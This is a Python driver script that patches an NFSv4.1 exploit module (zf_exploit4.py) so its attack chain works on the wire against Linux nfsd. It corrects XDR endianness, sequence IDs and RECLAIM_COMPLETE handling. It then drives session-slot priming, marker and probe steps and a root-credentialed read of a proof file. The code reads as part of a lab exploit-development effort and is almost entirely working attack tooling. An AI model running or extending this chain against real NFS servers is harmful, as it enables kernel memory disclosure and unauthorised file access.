#!/usr/bin/env python3
"""tf_e2e_patch.py -- TF-4 measurement driver for zf_exploit4.py.

WHY THIS FILE EXISTS (finding #1, blocking)
  zf_exploit4.py does `d32, q64 = C2.d32, C2.q64` (zf_exploit4.py:256) and
  chain2.d32 is `struct.unpack_from("<I", ...)` (chain2.py:175-177), i.e.
  LITTLE-endian.  XDR/RPC on the wire is BIG-endian.  Measured live on the
  cross-VM lab (inst-2 client -> inst-1 nfsd): the very first
  CREATE_SESSION(100,4) is answered cached=100 on the wire and the file reads
  0x64000000 = 1677721600 -> "ABORT: granted maxresp_cached=1677721600" at
  0.0 s, 2 RPCs.  zf_exploit4.py therefore cannot bootstrap at all; its 356
  offline checks never exercised the wire.  The same defect was already hit
  and shimmed for zf_exploit3.py (fin_quill.py:326-470).

  The SAME d32 is correct for NATIVE-endian kernel structs inside a leaked
  blob (parse_slot_bytes: sl_seqid/sl_status/cr_uid/cr_gid), so the fix must
  be per call site.  This file replaces only the XDR readers on the imported
  module object; zf_exploit4.py, chain2.py and slide*.py are NOT modified.

  Also: Client.seq starts at 1 and every SEQUENCE pre-increments, so a fresh
  session's first SEQUENCE would carry seqid 2 -> NFS4ERR_BAD_SEQID (10063).
  fin_quill made the same correction (Client.seq = 0).

usage:
  python3 tf_e2e_patch.py HOST PORT [--json out.json]        # full chain
  python3 tf_e2e_patch.py HOST PORT --page-hunt [--json ...] # page hunt
  python3 tf_e2e_patch.py HOST PORT --smoke                  # bootstrap only
"""
import json
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)

import zf_exploit4 as Z                                          # noqa: E402


def u32(b, o):
    return struct.unpack_from(">I", b, o)[0]


def P(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def xdr_shim(Z):
    def walk_be(r):
        """COMPOUND4res -> (status, [(opnum, op_status, result_offset)])."""
        if not r or len(r) < 12:
            return None, []
        off, tl = 4, u32(r, 4)
        off += 4 + tl + Z.C2.pad4(tl)
        if off + 4 > len(r):
            return None, []
        n = u32(r, off)
        off += 4
        ops = []
        for _ in range(n):
            if off + 8 > len(r):
                break
            opn, ost = u32(r, off), u32(r, off + 4)
            off += 8
            ops.append((opn, ost, off))
            if ost:
                break
            if opn == Z.OP_SEQUENCE:
                off += 36
            elif opn == Z.OP_GETFH:
                ln = u32(r, off)
                off += 4 + ln + Z.C2.pad4(ln)
            elif opn == Z.OP_READ:
                ln = u32(r, off + 4)
                off += 8 + ln + Z.C2.pad4(ln)
            elif opn == Z.OP_CREATE_SESSION:
                off += 16 + 8 + 56
            elif opn not in (Z.OP_PUTROOTFH, Z.OP_PUTFH, Z.OP_LOOKUP,
                             Z.OP_DESTROY, Z.OP_OPEN):
                break
        return u32(r, 0), ops

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None, b"", b""
            n = struct.unpack(">I", h)[0]
            last, n, part = bool(n & 0x80000000), n & 0x7FFFFFFF, b""
            while len(part) < n:
                got = self.s.recv(n - len(part))
                if not got:
                    return None, b"", b""
                part += got
            data += part
        self.full = data
        if len(data) < 24 or data[4:8] != P(1) or data[8:12] != P(0):
            return "rpc_reject", b"", data
        off = 20 + ((u32(data, 16) + 3) // 4) * 4
        if off + 8 > len(data):
            return None, b"", data
        if u32(data, off) != 0:
            return "accept_stat_%d" % u32(data, off), b"", data
        return u32(data, off + 4), data[off + 4:], data

    def create_session(self, cached, maxreqs, label="create_session"):
        if self.cid is None:
            self.exchange_id()
        self.csseq += 1
        st, body, _f = self.call([Z.build_create_session(self.cid, self.csseq,
                                                        cached, maxreqs)],
                                 label=label)
        st2, ops = Z.walk(body)
        Z.need(bool(ops) and not ops[0][1],
               "CREATE_SESSION(cached=%d,maxreqs=%d) failed (%s/%s)",
               cached, maxreqs, st, st2)
        o = ops[0][2]
        sid = body[o:o + 16]
        self.sids.append(sid)
        return sid, u32(body, o + 36), u32(body, o + 44)

    def export_fh(self, carrier):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTROOTFH)]
                                  + [P(Z.OP_LOOKUP) + Z.opaque(x) for x in Z.EXPORT]
                                  + [P(Z.OP_GETFH)],
                                  cred=Z.cred_unix(0, 0), label="export_fh")
        fh = next((body[o + 4:o + 4 + u32(body, o)] for n, s, o in Z.walk(body)[1]
                   if n == Z.OP_GETFH and not s), None)
        Z.need(fh is not None, "export %r not found", b"/".join(Z.EXPORT))
        return fh

    def lookup_fh(self, carrier, dirfh, name):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTFH) + Z.opaque(dirfh),
                                   P(Z.OP_LOOKUP) + Z.opaque(name),
                                   P(Z.OP_GETFH)],
                                  cred=Z.cred_unix(0, 0), label="lookup_fh")
        return next((body[o + 4:o + 4 + u32(body, o)] for n, s, o in Z.walk(body)[1]
                     if n == Z.OP_GETFH and not s), None)

    def open_fh(self, carrier, fh, clid, owner):
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_PUTFH) + Z.opaque(fh),
                                   Z.op_open(clid, owner)],
                                  cred=Z.cred_unix(0, 0), label="open")
        st, ops = Z.walk(body)
        for n, s, o in ops:
            if n == Z.OP_OPEN:
                return st, (None if s or o + 16 > len(body)
                            else body[o:o + 16])
        return st, None

    def read_proof(host, port, stats, name=Z.PROOF):
        c = Z.Client(host, port, stats, "proof")
        try:
            carrier, _c, _m = c.create_session(Z.MAXRESP_CACHED, 4)
            c.reclaim_complete(carrier)
            fh = c.lookup_fh(carrier, c.export_fh(carrier), name)
            if not fh:
                return None
            _st, sid = c.open_fh(carrier, fh, c.cid, b"proof")
            if not sid:
                return None
            c.seq += 1
            _st2, body, _f = c.call([Z.op_sequence(carrier, c.seq, 0, 0),
                                     Z.op_read(sid)],
                                    cred=Z.cred_unix(0, 0), label="read")
            out = []
            for n, s, o in Z.walk(body)[1]:
                if n == Z.OP_READ and not s and o + 12 <= len(body):
                    ln = u32(body, o + 8)
                    out.append(body[o + 12:o + 12 + ln])
            return b"".join(out)
        except (OSError, Z.Abort, Z.C2.Refuse):
            return None
        finally:
            c.t.close()

    def reclaim_complete(self, carrier):
        """finding #2: zf_exploit4.Client.reclaim_complete (zf_exploit4.py:2036)
        sends a BARE SEQUENCE and never OP_RECLAIM_COMPLETE (58).  nfsd then
        leaves NFSD4_CLIENT_RECLAIM_COMPLETE clear and every OPEN answers
        nfserr_grace = 10013 (fs/nfsd/nfs4proc.c:522 in 5.10), so open_gate()
        spins 90x1.5 s and aborts.  Send the real op; 10054 (COMPLETE_ALREADY)
        means a previous attempt already set the flag and is success."""
        self.seq += 1
        _st, body, _f = self.call([Z.op_sequence(carrier, self.seq, 0, 0),
                                   P(Z.OP_RECLAIM_COMPLETE) + P(0)],
                                  label="reclaim_complete")
        st2, ops = Z.walk(body)
        for n, s, o in ops:
            if n == Z.OP_RECLAIM_COMPLETE:
                return 0 if s in (0, 10054) else s
        return st2

    _cinit = Z.Client.__init__

    def cinit(self, *a, **kw):
        _cinit(self, *a, **kw)
        self.seq = 0

    Z.walk = walk_be
    Z.Transport.recv = recv
    Z.Client.create_session = create_session
    Z.Client.export_fh = export_fh
    Z.Client.lookup_fh = lookup_fh
    Z.Client.open_fh = open_fh
    Z.Client.reclaim_complete = reclaim_complete
    Z.Client.__init__ = cinit
    Z.read_proof = read_proof


xdr_shim(Z)


def smoke(host, port, path=None):
    stats = {}
    c = Z.Client(host, port, stats, "smoke")
    cid = c.exchange_id()
    print("[smoke] clientid=%016x" % cid, flush=True)
    sid, cached, reqs = c.create_session(Z.MAXRESP_CACHED, 42)
    print("[smoke] CREATE_SESSION sid=%s cached=%d maxreqs=%d"
          % (sid.hex(), cached, reqs), flush=True)
    print("[smoke] RECLAIM_COMPLETE -> %s" % (c.reclaim_complete(sid),), flush=True)
    fh = c.export_fh(sid)
    print("[smoke] export fh=%s (%d B)" % (fh.hex(), len(fh)), flush=True)
    f2 = c.lookup_fh(sid, fh, b"LISEZMOI.txt")
    print("[smoke] lookup LISEZMOI.txt -> %s"
          % (f2.hex() if f2 else None,), flush=True)
    if f2:
        st, sidd = c.open_fh(sid, f2, c.cid, b"smoke")
        print("[smoke] OPEN -> st=%s stateid=%s"
              % (st, sidd.hex() if sidd else None), flush=True)
    ident = Z.make_ident(1, tag="smk")
    ok = 0
    for i in range(42):
        st = c.sequence(sid, 1, 0, i,
                        cred=Z.cred_unix(ident.uid(i), 0, ident.gids(i)),
                        label="prime")[0]
        ok += st == Z.E_OK
    print("[smoke] prime 42 slots -> %d OK" % ok, flush=True)
    st = c.sequence(sid, 2, 1, 0, tag=Z.build_mark(),
                    cred=Z.cred_null(), label="mark")[0]
    print("[smoke] mark slot0 -> %s (%s)" % (st, Z.status_name(st)), flush=True)
    hits = [i for i in range(1, 42)
            if c.sequence(sid, Z.MARKSEQ, 1, i, label="probe")[0]
            == Z.E_REP_TOO_BIG_TO_CACHE]
    print("[smoke] probe hits=%s stats=%s" % (hits, stats), flush=True)
    c.t.close()
    out = dict(cid="%016x" % cid, cached=cached, reqs=reqs,
               fh=fh.hex(), open_st=st, hits=hits, stats=stats)
    if path:
        with open(path, "w") as fh_:
            json.dump(out, fh_, indent=1, default=str)
    return 0 if ok == 42 else 1


def main(argv):
    if "--smoke" in argv:
        argv = [a for a in argv if a != "--smoke"]
        import argparse
        ap = argparse.ArgumentParser()
        ap.add_argument("host")
        ap.add_argument("port", type=int, nargs="?", default=2049)
        ap.add_argument("--json")
        a = ap.parse_args(argv)
        return smoke(a.host, a.port, a.json)
    return Z.main(argv)


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
